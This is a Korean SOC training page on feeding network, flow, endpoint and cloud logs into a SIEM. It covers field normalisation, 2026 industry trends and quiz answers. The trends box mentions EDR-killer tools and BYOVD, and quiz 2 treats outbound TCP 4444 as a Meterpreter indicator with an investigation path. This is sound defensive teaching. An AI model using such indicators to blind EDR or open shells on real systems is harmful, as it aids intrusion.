| `sandbox` | 1 | 2026-12-03 14:20 | — | 내려받은 파일: 악성 |

1분도 안 돼서 압니다. 호스트 3대와 사용자 3명, 9일 전 첫 접촉, 비컨, 악성 다운로드 1건, 호스트 한 대의 EDR 경보 — 그리고 나머지 모든 것의 범위를 정할 시간 구간. 중앙 집중이 만드는 차이가 이것입니다.

## 데이터가 SIEM에 닿는 방법 { #how-data-gets }

SIEM 성공의 열쇠는 모든 종류의 <strong>쓸모 있는</strong> 데이터를 최대한 많이 넣는 것입니다. 문제는 SIEM이 주로 <strong>로그</strong>(텍스트 기록)를 다룬다는 점입니다. NetFlow나 패킷 데이터를 바로 받는 제품도 있지만, 일반적으로 네트워크 데이터는 원래 텍스트 로그가 아니어서 먼저 <strong>변환</strong>해야 합니다.

```text
   Network traffic --> [Tap / SPAN] --> [Extraction: Zeek, Suricata] --- JSON logs ---\
                                                                                     \
   Routers/switches --> NetFlow/IPFIX --> [Flow collector] -- convert to logs --------+--> SIEM
                                                                                     /     (parse,
   User systems & servers --> [Log agent] --------------- logs ---------------------+      normalise,
                                                                                    /       store,
   Cloud services --> [API connector / native integration] -- logs ----------------/        alert)
```

<strong>1. 원본 트래픽 → Zeek → 로그.</strong> 오픈소스 <strong>Zeek</strong> 같은 도구는 원본 트래픽을 지켜보며 각 연결과 프로토콜의 메타데이터를 요약하고, SIEM이 쉽게 받을 수 있는 로그(TSV나 JSON)로 씁니다. 바로 이게 원하는 것입니다. <strong>네트워크 활동을 엔드포인트 로그와 같은 곳에서 검색</strong>하는 것. 패킷 캡처 자체는 보통 센서에 남고, SIEM은 메타데이터와 필요할 때 패킷을 꺼낼 단서(예: Zeek `uid`나 시간 구간)를 갖습니다.

<strong>2. NetFlow → 수집기 → 로그.</strong> 흐름 기록은 바이너리이고 라우터가 <strong>흐름 수집기</strong>로 보내며, 수집기가 텍스트로 바꿀 수 있습니다. 예를 들어 JSON으로 내보낸 수집기의 기록:

```json
{"@timestamp":"2026-12-03T09:14:05.210Z","event.dataset":"netflow",
 "source.ip":"10.10.4.23","source.port":52114,"destination.ip":"203.0.113.80","destination.port":443,
 "network.transport":"tcp","network.packets":36210,"network.bytes":49812345,"event.duration":41882000000}
```

필드마다 앞 페이지의 흐름 기록을 SIEM의 공통 이름으로 바꾼 것입니다. `@timestamp`(흐름 시작), 출발지·목적지 주소와 포트, `network.transport`(TCP), 패킷과 바이트, `event.duration`(여기선 나노초 — 소스끼리 비교할 땐 단위를 확인하세요!).

<strong>3. 호스트 로그 → 에이전트 → SIEM.</strong> 엔드포인트 로그는 이미 텍스트(또는 구조화된 이벤트 로그)라서 넣기가 보통 간단합니다. <strong>로그 수집 에이전트</strong>가 Windows 이벤트 채널, Sysmon, `auditd`, 애플리케이션 로그 파일을 집어서 SIEM으로 보내 파싱하게 합니다. 어떤 에이전트는 가는 길에 바이너리 형식(Windows 이벤트 로그 형식 같은)을 JSON으로 바꿔 줍니다. 호스트 파트의 로그 파이프라인 섹션에서 깊이 다룹니다.

<strong>4. 클라우드 서비스 → 커넥터.</strong> SaaS와 클라우드 플랫폼은 API나 기본 연동으로 로그를 내보내고, SIEM(또는 수집기)이 주기적으로 가져오거나 스트림으로 받습니다.

### 정규화: 검색 한 번이 통하는 이유 { #normalisation }

소스마다 같은 것을 다르게 부릅니다. 모든 소스를 한 번에 검색하려면 SIEM이 그것들을 <strong>공통 필드 이름</strong>에 맞춰야 합니다. Elastic Common Schema(ECS), Open Cybersecurity Schema Framework(OCSF), 또는 SIEM 벤더 자체 모델 같은 스키마입니다.

| 소스 | "연결이 어디서 왔나"의 원래 필드 | 정규화된 필드 |
| --- | --- | --- |
| Zeek `conn.log` | `id.orig_h` | `source.ip` |
| 방화벽 syslog | `src` | `source.ip` |
| Sysmon 이벤트 3 | `SourceIp` | `source.ip` |
| 프록시 로그 | `c-ip`(클라이언트 IP) | `source.ip` |
| CloudTrail | `sourceIPAddress` | `source.ip` |

**[주의]** 정규화는 미묘한 오류가 숨어드는 곳입니다. 원래 주소 대신 방화벽이 *변환한*(NAT) 주소를 매핑하는 파서, 또는 시간 필드를 UTC가 아니라 현지 시각으로 파싱하는 것은 상관 분석을 소리 없이 망가뜨립니다. 여러 소스에 걸친 검색이 맞아야 "하는데" 안 맞으면, 그 활동이 없었다고 결론 내리기 전에 파싱부터 의심하세요.

## 섹션 정리 { #summary }

<strong>방어 가능한 네트워크 개념.</strong> 현대 네트워크를 지키려면 내부와 클라우드 네트워크의 이벤트가 보여야 하고, 엔드포인트 모니터링이 그걸 뒷받침할 세부를 더해야 합니다. 방어 가능한 네트워크에는 이런 것이 필요합니다.

- <strong>네트워크 데이터 모니터링</strong> — 인터넷과 오가는 트래픽, *그리고* 내부 네트워크 안의 트래픽, 클라우드 서비스와 오가고 그 안에서 도는 트래픽(예: VPC 흐름 로그), 그리고 적어도 중요한 트래픽에 대해서는 7계층 거래 데이터.
- <strong>엔드포인트·애플리케이션 데이터 모니터링</strong> — 데스크톱, 서버, 어플라이언스의 핵심 로그 수집, 설정·기준선·취약점 정보, 애플리케이션과 클라우드 서비스의 접근·감사 로그.

두 진영으로 생각하세요. "이동 중인 데이터"를 위한 <strong>네트워크 보안 모니터링</strong>, 엔드포인트의 "저장된 데이터"를 위한 <strong>지속적 보안 모니터링</strong>. 아키텍처 관점에서 모니터링을 하는 이유는, 네트워크에 어떤 트래픽이 있는지 이해해서 악성 트래픽을 가장 많이 막을 수 있는 곳에 예방 통제를 두고 우리 일을 쉽게 만들기 위해서입니다. 모든 걸 막을 수는 없으니, 내부 NSM 센서, 클라우드 제공자 로깅, 엔드포인트 수집이 경계를 뚫고 들어온 것을 찾는 필수적인 두 번째 층이 됩니다.

<strong>데이터 중앙 집중.</strong> 데이터를 한곳에 모으는 건 결정적입니다.

- 모든 도구가 스스로 로그를 만들거나 한곳에 모으지는 않습니다.
- 모든 데이터를 모으지 않으면 여러 시스템을 따로 써야 합니다. 고통스럽고, 실수가 잦고, 비효율적입니다.
- 로그 에이전트는 파일을 집고 바이너리 형식을 바꾸고, 수집기와 추출기는 흐름과 패킷을 로그로 바꿉니다.
- SIEM은 로그를 입력으로 받으므로, 텍스트가 아닌 데이터는 바꿔야 합니다.

그 모든 것이 검색하고, 시각화하고, 상관 분석하고, 최대한 정확하게 경보할 수 있는 SIEM에 모여야 합니다. 분석가의 주된 일은 데이터를 읽고 해석하는 것이니, 그 데이터는 손쉽게 닿고 맥락이 풍부해야 합니다.

이것으로 방어 가능한 네트워크와 데이터 소스 섹션을 마칩니다. 기초 파트의 다음 섹션인 *이벤트·경보·사고*에서는 SOC가 이 데이터로 무엇을 하는지 봅니다. 이벤트가 어떻게 경보가 되는지, 얼마나 모아야 하는지, 분류, 그리고 두 종류의 경보 — 시그니처와 이상 징후.

## 2026년 관점 { #trends }

!!! success "[2026 현재] 지금도 유효"
    "가능하면 둘 다, 하나만 골라야 한다면 엔드포인트"는 여전히 주류 관점이고, 두 시나리오는 여전히 현실적입니다 — 두 번째는 그 어느 때보다 더. 엔드포인트 데이터는 여전히 더 자세한 소스이고, 탭에서 오는 네트워크 데이터는 여전히 독립된 목격자입니다. 네트워크, 엔드포인트, 클라우드 데이터를 한 번에 검색하도록 모으는 것은 여전히 SIEM의 핵심 일이고, Zeek식 추출, 흐름 수집기, 에이전트, API 커넥터가 여전히 데이터를 거기로 보내는 방법입니다. 필드 이름 정규화도 여전히 소스를 넘나드는 검색과 상관 분석을 가능하게 하는 열쇠입니다.

!!! info "[변경됨] 바뀐 점"
    - **EDR 끄기가 이제 랜섬웨어 조직의 일상입니다.** 2025–26년 업계 연구는 "EDR 킬러"를 기본 장비로 설명합니다. ESET은 2026년에 실제로 쓰이는 이런 도구를 90개 가까이 추적한다고 보고했고, 가장 흔한 방법은 여전히 BYOVD이며 커널 접근 없이 작동하는 도구도 늘고 있습니다. 벤더들이 변조 방지와 취약 드라이버 차단 목록을 더했지만, 조언은 시나리오 2와 같습니다. 드라이버 설치와 권한 상승을 감시하고, 조용한 에이전트에 경보를 걸고, 독립된 네트워크 시야를 유지하세요.
    - **SIEM 시장이 통합됐습니다.** Cisco가 2024년에 Splunk 인수를 마쳤고, Palo Alto Networks는 2024년에 IBM의 QRadar SaaS 사업을 사서 고객을 자사 플랫폼으로 옮기고 있으며, Exabeam과 LogRhythm은 2024년에 합병했습니다. Gartner의 2026년 11월 SIEM 연구는 SIEM이 AI 지원 위협 탐지·조사·대응(TDIR)으로 넓어지고 있다고 설명합니다.
    - **Microsoft Sentinel이 Defender 포털로 옮겨 갔습니다.** Azure 포털에서의 Sentinel 관리는 종료되고 있고(날짜가 2027년 3월 31일로 연장됨), 더 싼 장기 보관을 위한 Sentinel 데이터 레이크가 2025년에 정식 출시됐습니다. 가치가 높은 데이터만 비싼 "핫" 검색 계층에 두는 계층형 저장으로의 큰 흐름의 일부입니다.
    - **보안 데이터 파이프라인이 별도 제품군이 됐습니다.** Cribl 같은 도구(그리고 SIEM 안의 파이프라인 기능)가 데이터가 SIEM이나 데이터 레이크에 닿기 전에 경로를 정하고, 거르고, 줄이고, 정규화합니다. 주된 목적은 수집 비용 통제입니다. OCSF(2024년 말 Linux Foundation에 합류)와 ECS 같은 스키마가 정규화를 더 이식성 있게 만듭니다.
    - **XDR과 NDR이 경계를 흐립니다.** XDR 플랫폼은 엔드포인트, 아이덴티티, 이메일, 클라우드 텔레메트리를 한 콘솔에서 상관 분석하고, NDR 제품은 네트워크 메타데이터에 행동 분석을 더합니다. 많은 SOC가 이제 XDR 콘솔에서 조사하고, SIEM은 장기 보관, 규정 준수, 도구 간 상관 분석에 씁니다. 여러분 SOC에서 어느 쪽이 무엇을 하는지 알아 두세요.
    - **Sysmon이 Windows 11과 Server 2025에 선택적 기능으로 내장됐습니다.** EDR이 없는 곳에서 풍부한 엔드포인트 로깅의 문턱을 낮추지만, 여전히 켜고, 설정하고, 전달해야 합니다.

!!! warning "[주의] 옛 방식대로 하면 틀리거나 위험한 것"
    - **EDR을 샀다고 네트워크 모니터링을 끄지 마세요.** 비관리 장비, 고장 난 에이전트, EDR 킬러가 바로 네트워크 목격자가 중요한 곳입니다.
    - **"EDR 경보 없음"을 "호스트 깨끗함"으로 읽지 마세요.** 그 시간 동안 에이전트가 살아서 보고하고 있었는지 먼저 확인하세요.
    - **모르는 파일을 샌드박스 판정만으로 판단하지 마세요.** 회피형 악성코드는 아무것도 안 보여 줄 수 있습니다. 실제로 무엇이 실행됐는지에 대한 엔드포인트 기록을 우선하세요.
    - **계획 없이 모든 걸 넣지 마세요.** 수집량이 보통 SIEM의 가장 큰 비용입니다. 어떤 데이터는 바로 검색돼야 하고, 어떤 건 더 싼 저장소에 둬도 되고, 어떤 건 요약해도 되는지(예: 패킷 대신 흐름) 정하세요.
    - **시험해 보지 않은 상관 분석을 믿지 마세요.** 소스를 넘나드는 검색에 기대기 전에 파서가 필드(특히 NAT 뒤의 IP와 시간대)를 제대로 매핑하는지 확인하세요.
    - **재구축이 가능한데 프로세스 트리만 보고 심각한 침해를 손으로 정리하지 마세요.** 공격자가 텔레메트리에 기록된 것보다 더 많이 바꿨을 수 있습니다.

## 확인 문제 { #quiz }

### 문제 1

관리자가 말합니다. "훌륭한 EDR을 방금 샀어요. 돈 아끼게 Zeek 센서는 끕시다." 센서를 유지해야 할 구체적인 논거 세 가지와, 두 데이터 종류를 함께 쓰는 탐지 하나를 제시하세요.

??? success "정답과 해설"
    논거: (1) <strong>비관리 장비</strong> — 프린터, IoT, 어플라이언스, 하이퍼바이저, 손님 장비는 EDR 에이전트를 돌릴 수 없고, 네트워크만 그것들을 봅니다. (2) <strong>엔드포인트는 믿을 수 없는 목격자</strong> — 공격자는 EDR을 일상적으로 끄거나 눈멀게 합니다(EDR 킬러, BYOVD, T1562.001). 탭으로 받는 센서는 침해된 호스트에서 끌 수 없어서 명령·제어, 측면 이동, 유출을 계속 기록합니다. (3) <strong>범위 빈틈과 고장</strong> — 늘 몇 퍼센트의 에이전트는 빠지거나 고장 나 있고, 네트워크 데이터는 조사 중 독립된 교차 확인과 싸게 오래가는 기록(몇 달 전 누가 누구와 통신했나)도 줍니다. 헌팅용 DNS와 TLS 메타데이터를 들어도 됩니다. 함께 쓰는 탐지: "<strong>지난 30분 동안 네트워크 데이터(DHCP 임대, Zeek 연결)에서 활동했지만 같은 기간 EDR 에이전트의 이벤트가 없는 호스트</strong>" — 고장 난 에이전트와 일부러 침묵시킨 에이전트를 모두 찾습니다.

### 문제 2

방화벽 로그에 `10.20.3.18`이 `203.0.113.9`의 TCP 4444로 나가다 차단됐다고 나옵니다. 방화벽 로그가 알려 주는 것, 알려 줄 수 없는 것, 그리고 다음에 찾아볼 엔드포인트 이벤트(각각의 뜻 포함)를 나열하세요.

??? success "정답과 해설"
    알려 주는 것: 출발지 호스트, 목적지 IP와 포트, 시각, 프로토콜, 그리고 정책이 <strong>차단</strong>했다는 것(그러니 그 연결은 성공하지 못함). 4444는 흔한 Meterpreter 기본 포트(T1571)라서 수상합니다. 알려 줄 수 <strong>없는</strong> 것: 어느 프로세스나 사용자가 시도했는지, 그 프로세스가 어떻게 시작됐는지, 허용된 포트의 다른 연결은 성공했는지, 호스트에서 무엇이 바뀌었는지. 다음 엔드포인트 확인: 목적지 `203.0.113.9:4444`에 대한 <strong>Sysmon 3</strong>(네트워크 연결)으로 `Image`와 `ProcessGuid`를 얻고, <strong>Sysmon 1 / 4688</strong>(프로세스 생성)로 그 프로세스의 명령줄, 사용자, <strong>부모</strong>를 봅니다 — Tomcat 같은 웹 서버 부모라면 공개 애플리케이션 공격(T1190)을 가리킵니다. <strong>Sysmon 11</strong>(파일 생성)로 그 실행 파일이 언제, 무엇에 의해 써졌는지, <strong>7045/4697</strong>(서비스 설치)이나 <strong>4698</strong>(예약 작업 생성)로 지속성을 봅니다. 그다음 같은 해시, 파일 이름, 목적지를 다른 호스트에서 SIEM으로 검색합니다.

### 문제 3

모든 데이터 소스가 "SIEM에 있는데도" `source.ip : "10.10.4.23"` 검색 한 번이 실제로 그 노트북이 관련된 이벤트를 놓칠 수 있는 이유를 설명하세요.

??? success "정답과 해설"
    여러 이유가 있습니다. (1) <strong>정규화 빈틈</strong> — 어떤 소스는 `source.ip`에 매핑돼 있지 않을 수 있습니다(예: 클라이언트 IP를 벤더 고유 필드에 저장하는 프록시). 그러면 절대 안 맞습니다. (2) <strong>방향</strong> — 어떤 이벤트에서는 노트북이 *목적지*입니다(들어오는 연결, DNS 응답). 그래서 `destination.ip`나 `related.ip` 같은 합친 필드도 필요합니다. (3) <strong>NAT와 프록시</strong> — 방화벽은 변환된 주소를 기록할 수 있고, 프록시를 지나는 트래픽은 바깥 방화벽에서 프록시 IP가 출발지로 보일 수 있습니다. (4) <strong>DHCP 변경</strong> — 노트북이 예전엔 다른 IP였을 수 있습니다. DHCP 로그로 시간에 따른 IP를 매핑해서 호스트 이름이나 MAC으로도 검색하세요. (5) <strong>SIEM에 아예 안 들어온 데이터</strong> — 원본 텔레메트리가 아니라 EDR 경보만 전달될 수 있고, 패킷 캡처와 일부 클라우드 로그는 다른 곳에 있을 수 있습니다. (6) <strong>시간</strong> — 시간대 파싱 오류로 이벤트가 검색 구간 밖으로 밀려날 수 있습니다. 교훈: 중앙 검색은 강력하지만, 각 소스가 어떻게 파싱되는지, 무엇이 거기 없는지 알아야 합니다.

## 관련 레퍼런스 { #related }

- [방어 가능한 네트워크와 데이터 소스 — 섹션 개요](index.md)
- [방어 가능한 네트워크와 모니터링의 두 면](network-endpoint-visibility.md) — 앞 페이지: NSM, CSM, 클라우드
- [SOC를 굴리는 것들](../soc-foundations/soc-info-docs-metrics.md) — 로그 흐름 다이어그램과 "로그가 없다고 공격이 없는 게 아니다"
- [로그 수집 방법](../log-pipeline/collection-methods.md) — 에이전트, WEF, 로그를 SIEM까지 보내기
- [로그 보강, 정규화, 저장](../log-pipeline/enrichment-normalization-storage.md) — 정규화와 스키마 깊이 보기
- [프로세스 생성 이벤트](../important-events/process-creation.md) — 4688과 Sysmon 1
- [서비스, 예약 작업, USB](../important-events/services-tasks-usb.md) — 7045, 4697, 4698
- [방화벽과 객체 접근 이벤트](../important-events/firewall-object-access.md) — 4946과 관련 이벤트
- [방어 무력화와 로그 삭제](../../../adversary/impair-defenses-log-clearing.md) — 공격자가 방어자를 눈멀게 하는 방법
- [엔드포인트 방어: EDR, DLP, UEBA](../endpoint-defense/paw-edr-dlp-ueba.md) — 엔드포인트 보안 제품군
